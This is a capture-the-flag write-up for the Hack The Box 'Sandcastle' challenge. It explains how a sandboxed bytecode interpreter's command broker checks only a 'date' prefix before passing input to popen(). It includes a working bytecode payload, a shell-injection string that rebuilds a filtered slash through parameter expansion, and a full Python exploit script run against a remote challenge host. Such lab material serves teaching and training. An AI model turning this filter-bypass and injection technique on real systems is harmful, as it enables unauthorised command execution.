---
type: challenge
platform: Hack The Box
category: "pwn"
difficulty: "hard"
status: Documents
date_started: 2026-07-20
date_completed: 2026-07-20
tags:
  - htb
  - challenge
---

# Sandcastle

## Overview

> [!note] Challenge Scenario
>
> > “I've created a custom language! I'll even let you try it out on my computer. Don't even think about doing something bad, it's completely locked down!”
>
> We are given a native interpreter and must write a program in its custom bytecode language that escapes the intended restrictions and invokes the flag reader.

## Enumeration

> [!warning] Not recorded
> No enumeration / reconnaissance steps were recorded in the available material.

## Vulnerability

### VM and Broker Architecture

The parent creates shared mappings and pipes, then forks three specialized children:

1. **VM worker:** interprets attacker-supplied bytecode. Its seccomp filter allows only `read`, `write`, and `exit`.
2. **Filesystem worker:** handles file operations under a broader but still restricted seccomp policy.
3. **EXEC worker:** handles command execution and installs no seccomp filter.

Four shared 255-byte regions carry RPC arguments and results. The relevant RPC actions are:

| Action | Operation                                                                    |
| -----: | ---------------------------------------------------------------------------- |
|    `0` | Write a shared region to stdout                                              |
|    `1` | Read stdin into a shared region                                              |
|    `2` | Read a file into result region 2                                             |
|    `3` | Write a file                                                                 |
|    `4` | Create a directory                                                           |
|    `5` | Execute the command in region 1 and return its first output line in region 2 |

Only a small subset of the VM instruction set is needed:

| Opcode | Encoding        | Purpose                                          |
| -----: | --------------- | ------------------------------------------------ |
|   `08` | `08 len data`   | Push `len` literal bytes onto the VM stack       |
|   `09` | `09 len dst`    | Copy bytes from the stack to shared region `dst` |
|   `0b` | `0b src dst`    | Copy 255 bytes between shared regions            |
|   `0c` | `0c action arg` | Request a broker RPC                             |
|  other | one byte        | Invalid opcode terminates execution              |

This process split resolves an important false lead: executing `execve` directly from the VM is not viable because the VM's seccomp filter kills it. Action 5 is viable because execution occurs in a different, unsandboxed process.

### Vulnerability Root Cause

Before dispatching filesystem or command requests, the controller removes every literal `.` and `/` from region 1. The EXEC path then:

1. requires the filtered command to begin with `date`;
2. verifies the trusted `../date` binary by MD5;
3. prepends `../` to the supplied command; and
4. calls `popen(command, "r")` on the complete string.

The first two checks establish that the command starts with the approved executable, but they do not establish that the remainder is merely an argument. Because `popen()` invokes a shell, metacharacters and shell expansions in the attacker-controlled suffix retain their meaning.

## Exploitation

### Payload Construction

The NUL-terminated command is 30 bytes. The complete bytecode performs these operations:

1. `08 1e <command>` — push the 30-byte command.
2. `09 1e 01` — copy it into command region 1.
3. `0c 05 00` — invoke EXEC action 5.
4. `0b 02 00` — copy the 255-byte result region 2 to output region 0.
5. `0c 00 ff` — invoke stdout write action 0 for 255 bytes.
6. `ff` — terminate on an invalid opcode.

The resulting 45-byte payload is:

```text
081e646174657c247b5057442525686f6d652a7d666c61672d72656164657200091e010c05000b02000c00ffff
```

The input parser uses the format string `%ud`: `%u` parses the number and the trailing `d` is a required literal. Sending `45d`, waiting for `Enter program:`, and only then sending the raw bytes avoids stdio read-ahead problems.

### Exploit

The following self-contained script builds the payload and handles the unusual framing:

```python
#!/usr/bin/env python3
import re
import socket
import sys



def recv_until(sock: socket.socket, marker: bytes) -> bytes:
    data = b""
    while marker not in data:
        chunk = sock.recv(4096)
        if not chunk:
            raise RuntimeError(f"connection closed before {marker!r}: {data!r}")
        data += chunk
    return data


cmd = b"date|${PWD%%home*}flag-reader\0"
assert len(cmd) == 30
assert b"/" not in cmd and b"." not in cmd

payload = (
    bytes([0x08, len(cmd)]) + cmd          # push command
    + bytes([0x09, len(cmd), 0x01])       # stack -> region 1
    + bytes([0x0c, 0x05, 0x00])           # EXEC
    + bytes([0x0b, 0x02, 0x00])           # region 2 -> region 0
    + bytes([0x0c, 0x00, 0xff])           # write stdout
    + b"\xff"                              # terminate
)
assert len(payload) == 45


if len(sys.argv) != 3:
    raise SystemExit(f"usage: {sys.argv[0]} HOST PORT")

with socket.create_connection((sys.argv[1], int(sys.argv[2])), timeout=10) as sock:
    recv_until(sock, b"Enter size of program (Max 800 bytes): ")
    sock.sendall(str(len(payload)).encode() + b"d")
    output = recv_until(sock, b"Enter program: \n")
    sock.sendall(payload)

    while not (match := re.search(rb"HTB\{[^}\r\n]+\}", output)):
        chunk = sock.recv(4096)
        if not chunk:
            raise RuntimeError(f"flag not found: {output!r}")
        output += chunk
    print(match.group().decode())
```

Run it as:

```console
$ python3 remote_solve.py 154.57.164.78 31191
HTB{REDACTED}
```

> [!info] Additional Notes
>
> ### Overview
>
> The challenge implements a small bytecode VM whose dangerous operations are delegated to broker processes. Although the VM process is tightly restricted by seccomp, its intended `EXEC` RPC reaches a separate, unsandboxed worker. The worker validates only a command prefix and then passes the whole string to `popen()`, allowing shell injection without memory corruption or a race.
>
> ### Artifact Triage
>
> The supplied `pwn_sandcastle/sandcastle` is a stripped amd64 ELF with partial RELRO, stack canaries, NX, no PIE, and Intel SHSTK/IBT metadata. These mitigations initially suggest a binary exploitation problem, but the deployment files expose a simpler semantic target:
>
> ```dockerfile
> RUN echo '#!/bin/sh\necho "HTB{fake_flag_for_testing}"' > /flag-reader && \
>     chmod +x /flag-reader
>
>
> USER ctf
> RUN cp $(which date) /home/ctf/date
> WORKDIR /home/ctf/sandcastle
> ```
>
> The service launches the interpreter through `socat`. Thus, the objective is to make the custom program execute `/flag-reader` despite the interpreter's restrictions.
>
> ### Sanitizer Bypass
>
> The injected command is:
>
> ```sh
> date|${PWD%%home*}flag-reader
> ```
>
> It contains neither a literal slash nor a literal dot, so the controller's deletion filter leaves it unchanged. In the deployment directory, `PWD` is `/home/ctf/sandcastle`. POSIX shell parameter expansion `${PWD%%home*}` removes the longest suffix matching `home*`, leaving `/`. After the worker adds its prefix, the shell evaluates:
>
> ```sh
> ../date|/flag-reader
> ```
>
> The pipeline is useful for two reasons. It satisfies the `date` prefix requirement, and `popen()` sees the pipeline's stdout. The flag reader does not consume stdin, so the date output is discarded while `/flag-reader` produces the first captured line: the flag.
>
> ### Verification
>
> The local Docker environment prints `HTB{fake_flag_for_testing}`. On an amd64 host the original binary can be tested directly. During analysis on an arm64 host, QEMU returned `EINVAL` while installing seccomp, so the local-only `sandcastle.noseccomp` artifact patched only the two seccomp-install helpers to return. The exploit logic itself was unchanged.
>
> The remote service at `154.57.164.78:31191` returned the real flag shown above.
>
> ### Alternative Paths and Resolved Hypotheses
>
> - **Direct execution from the VM:** not viable. The VM worker permits only `read`, `write`, and `exit`; `execve` is blocked by seccomp.
> - **VM memory corruption:** real but unnecessary. Stack-pointer operations have no bounds checks, enabling arbitrary virtual-address reads and writes within the VM process. This does not directly cross process boundaries and is not needed for the solution.
> - **Race or descriptor crossover:** unnecessary. Children inherit unrelated pipe descriptors, so VM memory corruption could deterministically redirect RPC pipe descriptors, but no timing race is required. The intended action 5 path already exposes command injection.
>
> ### Lessons and Key Indicators
>
> Use this technique when:
>
> - a sandboxed interpreter delegates privileged operations to less-restricted broker processes;
> - an approved executable prefix is followed by attacker-controlled text passed to `system()`, `popen()`, or a shell;
> - a filter removes dangerous output characters but allows shell expansion syntax that can reconstruct them later;
> - shell pipelines can alter which process supplies the output captured by the application.
>
> The central lesson is to assess restrictions at the process that performs the dangerous operation. A strict VM seccomp policy does not protect an unsandboxed broker, and validating only the beginning of a shell command does not constrain the rest of its grammar.

## Flag

`HTB{...}`
